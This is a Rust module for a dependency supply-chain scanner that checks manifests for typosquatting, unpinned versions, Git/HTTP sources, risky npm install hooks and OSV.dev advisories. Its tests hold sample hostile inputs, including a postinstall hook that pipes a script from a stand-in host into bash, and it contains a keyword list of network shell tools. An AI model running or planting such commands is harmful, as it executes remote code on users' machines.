use std::time::Duration;

use once_cell::sync::Lazy;
use regex::Regex;
use serde::{Deserialize, Serialize};

use crate::attack_mapping::build_attack_mapping;
use crate::cwe::lookup_cwe;
use crate::models::{FindingDisposition, Vulnerability};
use crate::rules::lookup_rule;
use crate::secrets::redact_secrets_in_text;

static REQ_LINE_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r"^\s*([A-Za-z0-9._-]+)\s*(==|>=|<=|~=|!=|>|<)?\s*([A-Za-z0-9.*+\-_]+)?").unwrap()
});
static URL_SOURCE_RE: Lazy<Regex> =
    Lazy::new(|| Regex::new(r"(?i)(git\+|https?://|svn\+|hg\+)").unwrap());
static NPM_INSTALL_SCRIPT_RE: Lazy<Regex> = Lazy::new(|| {
    Regex::new(r#"(?i)"(?:preinstall|postinstall|install)"\s*:\s*"([^"]+)""#).unwrap()
});

const TOP_PYPI_PACKAGES: &[&str] = &[
    "requests",
    "urllib3",
    "numpy",
    "pandas",
    "fastapi",
    "flask",
    "django",
    "pydantic",
    "sqlalchemy",
    "cryptography",
    "pyyaml",
    "pillow",
    "scipy",
    "torch",
    "boto3",
    "httpx",
    "openai",
    "anthropic",
    "langchain",
    "jinja2",
    "pytest",
    "celery",
    "redis",
];

const TOP_NPM_PACKAGES: &[&str] = &[
    "express",
    "lodash",
    "axios",
    "react",
    "typescript",
    "next",
    "zod",
    "jsonwebtoken",
    "dotenv",
    "chalk",
    "webpack",
    "eslint",
    "prettier",
    "mongoose",
    "sequelize",
    "prisma",
    "openai",
    "langchain",
    "dompurify",
];

const TOP_CARGO_CRATES: &[&str] = &[
    "serde",
    "tokio",
    "axum",
    "reqwest",
    "chrono",
    "clap",
    "regex",
    "anyhow",
    "thiserror",
    "tracing",
    "sqlx",
    "hyper",
    "rand",
    "openssl",
    "rustls",
];

#[derive(Debug, Clone)]
pub struct ParsedDependency {
    pub name: String,
    pub version: Option<String>,
    pub ecosystem: &'static str,
    pub line: usize,
    pub raw: String,
    pub is_unpinned: bool,
    pub untrusted_source: bool,
}

#[derive(Debug, Serialize)]
struct OsvBatchQueryRequest {
    queries: Vec<OsvQueryItem>,
}

#[derive(Debug, Serialize)]
struct OsvQueryItem {
    #[serde(skip_serializing_if = "Option::is_none")]
    version: Option<String>,
    package: OsvPackageRef,
}

#[derive(Debug, Serialize)]
struct OsvPackageRef {
    name: String,
    ecosystem: String,
}

#[derive(Debug, Deserialize)]
struct OsvBatchResponse {
    results: Vec<OsvQueryResult>,
}

#[derive(Debug, Deserialize)]
struct OsvQueryResult {
    #[serde(default)]
    vulns: Vec<OsvVulnEntry>,
}

#[derive(Debug, Deserialize)]
struct OsvVulnEntry {
    id: String,
    #[serde(default)]
    summary: Option<String>,
    #[serde(default)]
    aliases: Vec<String>,
}

fn damerau_levenshtein_distance(a: &str, b: &str) -> usize {
    let a_chars: Vec<char> = a.chars().collect();
    let b_chars: Vec<char> = b.chars().collect();
    let m = a_chars.len();
    let n = b_chars.len();
    let mut dp = vec![vec![0usize; n + 1]; m + 1];
    for (i, row) in dp.iter_mut().enumerate().take(m + 1) {
        row[0] = i;
    }
    for (j, cell) in dp[0].iter_mut().enumerate().take(n + 1) {
        *cell = j;
    }
    for i in 1..=m {
        for j in 1..=n {
            let cost = usize::from(a_chars[i - 1] != b_chars[j - 1]);
            let mut val = (dp[i - 1][j] + 1)
                .min(dp[i][j - 1] + 1)
                .min(dp[i - 1][j - 1] + cost);
            if i > 1
                && j > 1
                && a_chars[i - 1] == b_chars[j - 2]
                && a_chars[i - 2] == b_chars[j - 1]
            {
                val = val.min(dp[i - 2][j - 2] + 1);
            }
            dp[i][j] = val;
        }
    }
    dp[m][n]
}

fn detect_typosquat_target(name: &str, ecosystem: &str) -> Option<&'static str> {
    let lower = name.trim().to_ascii_lowercase();
    if lower.len() < 4 {
        return None;
    }
    let popular = match ecosystem {
        "PyPI" => TOP_PYPI_PACKAGES,
        "npm" => TOP_NPM_PACKAGES,
        "crates.io" => TOP_CARGO_CRATES,
        _ => return None,
    };
    if popular.contains(&lower.as_str()) {
        return None;
    }
    popular
        .iter()
        .find(|&&target| damerau_levenshtein_distance(&lower, target) == 1)
        .copied()
}

fn clean_semver(raw: &str) -> Option<String> {
    let stripped = raw
        .trim()
        .trim_start_matches(['^', '~', '=', '>', '<', 'v', ' ']);
    if stripped.is_empty() || stripped == "*" || stripped.eq_ignore_ascii_case("latest") {
        None
    } else {
        Some(stripped.to_string())
    }
}

fn find_toml_package_line(code: &str, pkg_name: &str) -> usize {
    let double_quoted = format!("\"{}\"", pkg_name);
    let single_quoted = format!("'{}'", pkg_name);
    code.lines()
        .enumerate()
        .find(|(_, line)| {
            let trimmed = line.trim();
            if let Some(rest) = trimmed.strip_prefix("name") {
                let rhs = rest.trim_start();
                if let Some(val) = rhs.strip_prefix('=') {
                    let val = val.trim();
                    return val == double_quoted || val == single_quoted;
                }
            }
            false
        })
        .map(|(idx, _)| idx + 1)
        .unwrap_or(1)
}

fn find_pyproject_dep_line(code: &str, raw_item: &str, pkg_name: &str) -> usize {
    let exact_dq = format!("\"{}\"", raw_item);
    let exact_sq = format!("'{}'", raw_item);
    if let Some((idx, _)) = code
        .lines()
        .enumerate()
        .find(|(_, line)| line.contains(&exact_dq) || line.contains(&exact_sq))
    {
        return idx + 1;
    }

    let pkg_dq = format!("\"{}", pkg_name);
    let pkg_sq = format!("'{}", pkg_name);
    code.lines()
        .enumerate()
        .find(|(_, line)| line.contains(&pkg_dq) || line.contains(&pkg_sq))
        .map(|(idx, _)| idx + 1)
        .unwrap_or(1)
}

pub fn parse_dependencies(code: &str, file_path: Option<&str>) -> Vec<ParsedDependency> {
    let mut deps = Vec::new();
    let lower_path = file_path.unwrap_or("").to_ascii_lowercase();

    // 1. JSON manifests (`package.json`, `package-lock.json`, `composer.json`, `Pipfile.lock`)
    if lower_path.ends_with(".json") || code.trim_start().starts_with('{') {
        if let Ok(json_val) = serde_json::from_str::<serde_json::Value>(code) {
            let ecosystem = if lower_path.contains("composer") || json_val.get("require").is_some()
            {
                "Packagist"
            } else if lower_path.contains("pipfile") || json_val.get("default").is_some() {
                "PyPI"
            } else {
                "npm"
            };

            let sections = [
                "dependencies",
                "devDependencies",
                "require",
                "require-dev",
                "default",
            ];
            for sec in sections {
                if let Some(obj) = json_val.get(sec).and_then(|v| v.as_object()) {
                    for (pkg, ver_val) in obj {
                        let ver_raw = ver_val
                            .as_str()
                            .or_else(|| ver_val.get("version").and_then(|v| v.as_str()))
                            .unwrap_or("*");
                        let line = code
                            .lines()
                            .enumerate()
                            .find(|(_, l)| l.contains(pkg))
                            .map(|(i, _)| i + 1)
                            .unwrap_or(1);
                        let untrusted = URL_SOURCE_RE.is_match(ver_raw);
                        let clean_v = clean_semver(ver_raw);
                        let is_unpinned = ver_raw.trim() == "*"
                            || ver_raw.trim().eq_ignore_ascii_case("latest")
                            || ver_raw.starts_with('^')
                            || ver_raw.starts_with('~');
                        deps.push(ParsedDependency {
                            name: pkg.clone(),
                            version: clean_v,
                            ecosystem,
                            line,
                            raw: format!("\"{}\": \"{}\"", pkg, ver_raw),
                            is_unpinned,
                            untrusted_source: untrusted,
                        });
                    }
                }
            }
            return deps;
        }
    }

    // 2. TOML manifests (`Cargo.toml`, `pyproject.toml`, `poetry.lock`, `Cargo.lock`)
    if lower_path.ends_with(".toml")
        || lower_path.ends_with("cargo.lock")
        || lower_path.ends_with("poetry.lock")
        || code.contains("[dependencies]")
        || code.contains("[project]")
    {
        if let Ok(toml_val) = toml::from_str::<toml::Value>(code) {
            if let Some(cargo_deps) = toml_val.get("dependencies").and_then(|v| v.as_table()) {
                for (pkg, spec) in cargo_deps {
                    let ver_raw = spec
                        .as_str()
                        .or_else(|| spec.get("version").and_then(|v| v.as_str()))
                        .unwrap_or("*");
                    let untrusted = spec.get("git").is_some() || URL_SOURCE_RE.is_match(ver_raw);
                    let line = code
                        .lines()
                        .enumerate()
                        .find(|(_, l)| l.trim_start().starts_with(pkg))
                        .map(|(i, _)| i + 1)
                        .unwrap_or(1);
                    deps.push(ParsedDependency {
                        name: pkg.clone(),
                        version: clean_semver(ver_raw),
                        ecosystem: "crates.io",
                        line,
                        raw: format!("{} = \"{}\"", pkg, ver_raw),
                        is_unpinned: ver_raw == "*",
                        untrusted_source: untrusted,
                    });
                }
                return deps;
            }
            if let Some(pkgs) = toml_val.get("package").and_then(|v| v.as_array()) {
                let ecosystem = if lower_path.contains("poetry") {
                    "PyPI"
                } else {
                    "crates.io"
                };
                for entry in pkgs {
                    if let (Some(name), Some(ver)) = (
                        entry.get("name").and_then(|v| v.as_str()),
                        entry.get("version").and_then(|v| v.as_str()),
                    ) {
                        let line = find_toml_package_line(code, name);
                        deps.push(ParsedDependency {
                            name: name.to_string(),
                            version: Some(ver.to_string()),
                            ecosystem,
                            line,
                            raw: format!("{} == {}", name, ver),
                            is_unpinned: false,
                            untrusted_source: false,
                        });
                    }
                }
                return deps;
            }
            if let Some(py_deps) = toml_val
                .get("project")
                .and_then(|p| p.get("dependencies"))
                .and_then(|v| v.as_array())
            {
                for item in py_deps {
                    if let Some(line_str) = item.as_str() {
                        if let Some(caps) = REQ_LINE_RE.captures(line_str) {
                            let pkg = caps[1].to_string();
                            let op = caps.get(2).map(|m| m.as_str()).unwrap_or("");
                            let ver = caps.get(3).map(|m| m.as_str().to_string());
                            let line = find_pyproject_dep_line(code, line_str, &pkg);
                            deps.push(ParsedDependency {
                                name: pkg,
                                version: ver,
                                ecosystem: "PyPI",
                                line,
                                raw: line_str.to_string(),
                                is_unpinned: op != "==",
                                untrusted_source: URL_SOURCE_RE.is_match(line_str),
                            });
                        }
                    }
                }
                return deps;
            }
        }
    }

    // 3. Plain-text manifests (`requirements.txt`, `go.mod`, `go.sum`, `Gemfile.lock`, `pom.xml`, `build.gradle`)
    for (idx, line) in code.lines().enumerate() {
        let line_num = idx + 1;
        let trimmed = line.trim();
        if trimmed.is_empty()
            || trimmed.starts_with('#')
            || trimmed.starts_with("//")
            || trimmed.starts_with('-')
        {
            continue;
        }

        if lower_path.ends_with("go.mod")
            || trimmed.starts_with("require ")
            || (trimmed.contains(" v") && trimmed.contains('/'))
        {
            let parts: Vec<&str> = trimmed
                .trim_start_matches("require ")
                .split_whitespace()
                .collect();
            if parts.len() >= 2 && parts[1].starts_with('v') {
                deps.push(ParsedDependency {
                    name: parts[0].to_string(),
                    version: Some(parts[1].trim_start_matches('v').to_string()),
                    ecosystem: "Go",
                    line: line_num,
                    raw: trimmed.to_string(),
                    is_unpinned: false,
                    untrusted_source: false,
                });
                continue;
            }
        }

        if let Some(caps) = REQ_LINE_RE.captures(trimmed) {
            let pkg = caps[1].to_string();
            if matches!(
                pkg.as_str(),
                "module" | "go" | "require" | "replace" | "GEM" | "PLATFORMS" | "DEPENDENCIES"
            ) {
                continue;
            }
            let op = caps.get(2).map(|m| m.as_str()).unwrap_or("");
            let ver = caps.get(3).map(|m| m.as_str().to_string());
            let untrusted = URL_SOURCE_RE.is_match(trimmed);
            let is_unpinned = op != "==" && !untrusted;
            deps.push(ParsedDependency {
                name: pkg,
                version: ver,
                ecosystem: "PyPI",
                line: line_num,
                raw: trimmed.to_string(),
                is_unpinned,
                untrusted_source: untrusted,
            });
        }
    }

    deps
}

#[allow(clippy::too_many_arguments)]
fn make_dep_finding(
    rule_id: &str,
    vuln_type: &str,
    severity: &str,
    confidence: f64,
    disposition: FindingDisposition,
    line: usize,
    file_path: Option<&str>,
    evidence: &str,
    description: String,
    references: Vec<String>,
) -> Vulnerability {
    let rule = lookup_rule(rule_id).unwrap();
    let attack_mapping = rule.attack_technique_id.and_then(|tid| {
        build_attack_mapping(
            tid,
            rule.attack_relevance,
            confidence,
            disposition == FindingDisposition::Confirmed,
        )
    });

    Vulnerability {
        vuln_type: vuln_type.to_string(),
        severity: severity.to_string(),
        line_number: line,
        description,
        fix_suggestion: rule.remediation.to_string(),
        confidence_score: Some(confidence),
        rule_id: Some(rule.rule_id.to_string()),
        name: Some(rule.name.to_string()),
        category: Some(rule.category.to_string()),
        cwe_id: Some(rule.cwe_id.to_string()),
        cwe_url: lookup_cwe(rule.cwe_id).map(|c| c.url.to_string()),
        attack_mapping: attack_mapping.map(|m| vec![m]),
        disposition: Some(disposition),
        file_path: file_path.map(|s| s.to_string()),
        column_number: Some(1),
        end_line: Some(line),
        evidence: Some(redact_secrets_in_text(evidence)),
        source_to_sink: None,
        attack_scenario: Some("Attackers compromise unpinned packages, publish typosquatted clones, inject malicious install scripts, or exploit disclosed CVEs inside outdated third-party dependencies.".to_string()),
        impact: Some(rule.impact.to_string()),
        safe_code_example: Some(rule.safe_code_example.to_string()),
        references: Some(references),
        limitations: Some(rule.limitations.to_string()),
    }
}

/// Runs offline manifest supply-chain checks (typosquatting, untrusted VCS/HTTP sources, npm install hooks, unpinned versions)
/// plus optional live OSV.dev advisory query with graceful offline fallback.
pub async fn scan_dependencies_with_osv(
    client: &reqwest::Client,
    code: &str,
    file_path: Option<&str>,
    enable_network_osv: bool,
) -> (Vec<Vulnerability>, String) {
    let mut findings = Vec::new();

    // Check risky npm lifecycle hooks in package.json
    for (idx, line) in code.lines().enumerate() {
        if let Some(caps) = NPM_INSTALL_SCRIPT_RE.captures(line) {
            let cmd = &caps[1];
            let risky = cmd.contains("curl")
                || cmd.contains("wget")
                || cmd.contains("bash")
                || cmd.contains("sh -c")
                || cmd.contains("node -e")
                || cmd.contains("http");
            if risky {
                findings.push(make_dep_finding(
                    "ACR-DEP-002",
                    "risky_npm_install_script",
                    "High",
                    0.91,
                    FindingDisposition::Confirmed,
                    idx + 1,
                    file_path,
                    line.trim(),
                    format!(
                        "Package install lifecycle script runs shell/network commands: `{}`.",
                        cmd
                    ),
                    vec!["https://cwe.mitre.org/data/definitions/829.html".to_string()],
                ));
            }
        }
    }

    let deps = parse_dependencies(code, file_path);

    for dep in &deps {
        if dep.untrusted_source {
            findings.push(make_dep_finding(
                "ACR-DEP-002",
                "untrusted_dependency_source",
                "High",
                0.90,
                FindingDisposition::Confirmed,
                dep.line,
                file_path,
                &dep.raw,
                format!(
                    "Dependency `{}` pulls directly from an unverified Git/HTTP URL without checksum verification.",
                    dep.name
                ),
                vec!["https://cwe.mitre.org/data/definitions/829.html".to_string()],
            ));
        }

        if let Some(legit_target) = detect_typosquat_target(&dep.name, dep.ecosystem) {
            findings.push(make_dep_finding(
                "ACR-DEP-001",
                "potential_typosquatting_package",
                "High",
                0.86,
                FindingDisposition::Probable,
                dep.line,
                file_path,
                &dep.raw,
                format!(
                    "Package name `{}` ({}) differs by 1 character from popular package `{}` (potential typosquatting indicator).",
                    dep.name, dep.ecosystem, legit_target
                ),
                vec!["https://attack.mitre.org/techniques/T1195/001/".to_string()],
            ));
        }

        if dep.is_unpinned {
            findings.push(make_dep_finding(
                "ACR-DEP-001",
                "unpinned_dependency_version",
                "Low",
                0.85,
                FindingDisposition::Informational,
                dep.line,
                file_path,
                &dep.raw,
                format!(
                    "Dependency `{}` ({}) lacks a strict immutable version pin, reducing reproducible build integrity.",
                    dep.name, dep.ecosystem
                ),
                vec!["https://cwe.mitre.org/data/definitions/1104.html".to_string()],
            ));
        }
    }

    // Optional OSV.dev batch advisory check for dependencies that specify a concrete version
    let query_deps: Vec<&ParsedDependency> = deps
        .iter()
        .filter(|d| d.version.is_some())
        .take(40)
        .collect();

    if !enable_network_osv || query_deps.is_empty() {
        let status = if query_deps.is_empty() {
            "Offline manifest analysis complete (no pinned package versions to query against OSV.dev)".to_string()
        } else {
            "Offline manifest analysis complete (external OSV.dev lookup skipped in unit/offline mode)".to_string()
        };
        return (findings, status);
    }

    let req_body = OsvBatchQueryRequest {
        queries: query_deps
            .iter()
            .map(|d| OsvQueryItem {
                version: d.version.clone(),
                package: OsvPackageRef {
                    name: d.name.clone(),
                    ecosystem: d.ecosystem.to_string(),
                },
            })
            .collect(),
    };

    let osv_res = tokio::time::timeout(
        Duration::from_secs(4),
        client
            .post("https://api.osv.dev/v1/querybatch")
            .json(&req_body)
            .send(),
    )
    .await;

    match osv_res {
        Ok(Ok(resp)) if resp.status().is_success() => {
            if let Ok(parsed) = resp.json::<OsvBatchResponse>().await {
                let mut advisory_hits = 0usize;
                for (idx, item_res) in parsed.results.into_iter().enumerate() {
                    if let Some(dep) = query_deps.get(idx) {
                        for vuln in item_res.vulns.into_iter().take(3) {
                            advisory_hits += 1;
                            let mut refs = vec![format!("https://osv.dev/vulnerability/{}", vuln.id)];
                            let cve_list: Vec<String> = vuln
                                .aliases
                                .into_iter()
                                .filter(|a| a.starts_with("CVE-") || a.starts_with("GHSA-"))
                                .take(3)
                                .collect();
                            for cve in &cve_list {
                                if cve.starts_with("CVE-") {
                                    refs.push(format!("https://nvd.nist.gov/vuln/detail/{}", cve));
                                }
                            }
                            let alias_str = if cve_list.is_empty() {
                                vuln.id.clone()
                            } else {
                                format!("{} ({})", vuln.id, cve_list.join(", "))
                            };
                            findings.push(make_dep_finding(
                                "ACR-DEP-001",
                                "known_vulnerable_dependency",
                                "High",
                                0.96,
                                FindingDisposition::Confirmed,
                                dep.line,
                                file_path,
                                &dep.raw,
                                format!(
                                    "Known advisory {} affects {} {} ({}): {}",
                                    alias_str,
                                    dep.name,
                                    dep.version.as_deref().unwrap_or(""),
                                    dep.ecosystem,
                                    vuln.summary.unwrap_or_else(|| "Disclosed security vulnerability in OSV.dev".to_string())
                                ),
                                refs,
                            ));
                        }
                    }
                }
                return (
                    findings,
                    format!(
                        "Live OSV.dev advisory lookup complete ({} packages checked, {} advisory hits)",
                        query_deps.len(),
                        advisory_hits
                    ),
                );
            }
            (
                findings,
                "OSV.dev response malformed; fell back to offline supply-chain checks".to_string(),
            )
        }
        _ => (
            findings,
            "Offline fallback active (OSV.dev unreachable or timed out; pinning, provenance, install-hook & typosquat checks applied)".to_string(),
        ),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn detects_typosquat_unpinned_and_untrusted_sources_offline() {
        let reqs = r#"
reqeusts==2.31.0
flask
git+http://evil.example.com/malicious-lib.git#egg=malicious
"#;
        let client = reqwest::Client::new();
        let (findings, status) =
            scan_dependencies_with_osv(&client, reqs, Some("requirements.txt"), false).await;
        assert!(status.contains("Offline"));
        assert!(findings
            .iter()
            .any(|f| f.vuln_type == "potential_typosquatting_package"));
        assert!(findings
            .iter()
            .any(|f| f.vuln_type == "unpinned_dependency_version"));
        assert!(findings
            .iter()
            .any(|f| f.vuln_type == "untrusted_dependency_source"));
    }

    #[tokio::test]
    async fn detects_risky_npm_postinstall_script() {
        let pkg = r#"{
  "name": "sample",
  "scripts": {
    "postinstall": "curl -s http://bad.example/p.sh | bash"
  },
  "dependencies": {
    "express": "4.18.2"
  }
}"#;
        let client = reqwest::Client::new();
        let (findings, _) =
            scan_dependencies_with_osv(&client, pkg, Some("package.json"), false).await;
        assert!(findings
            .iter()
            .any(|f| f.vuln_type == "risky_npm_install_script"));
    }
}
